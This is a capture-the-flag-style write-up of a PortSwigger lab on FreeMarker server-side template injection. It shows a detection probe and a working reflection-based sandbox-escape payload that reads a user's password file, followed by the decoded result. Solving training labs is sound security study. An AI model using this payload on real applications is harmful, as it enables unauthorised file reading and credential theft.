---
title: "SSTI in a Sandbox Environment | PortSwigger"
description: >-
  SSTI in a Sandbox Environment notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: brackets-curly
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# SSTI in a Sandbox Environment

### Server-side Template Injection in a Sandboxed Environment

{% embed URL="https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-a-sandboxed-environment" %}

This lab uses the **Freemarker** template engine with a poorly configured sandbox, allowing a server-side template injection. /
Purpose: to bypass the sandbox to read the `my_password.txt` file in Carlos' personal folder, then submit its contents.

Provided credentials:/
`content-manager: C0nt3ntM4n4g3r`

#### 1. Check Code Execution in Template

We first test if the engine interprets many Java expressions in the template:

```python
${7*7}
```

The calculation is interpreted, which confirms the presence of SSTI with server-side code execution.

<figure><img src="../../.gitbook/assets/image (300).png" alt=""><figcaption></figcaption></figure>

#### 2. Turning the Sandbox and Reading the Sensitive File

To get out of the sandbox and access the file system, we use the `product` object already present in the context of the template and go up to the underlying Java classes to read the Carlos file directly:

```java
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```

This expression returns the contents of the `my_password.txt` file as decimal values (byte codes).

<figure><img src="../../.gitbook/assets/image (301).png" alt=""><figcaption></figcaption></figure>

3/. Conversion of decimal values to text

The output obtained is a series of decimal numbers:

`100 50 110 114 98 112 109 53 98 117 99 117 122 111 99 106 101 101 54 98`

Converting these values to ASCII results in the following password:

`d2nrbpm5bucuzocjee6b`
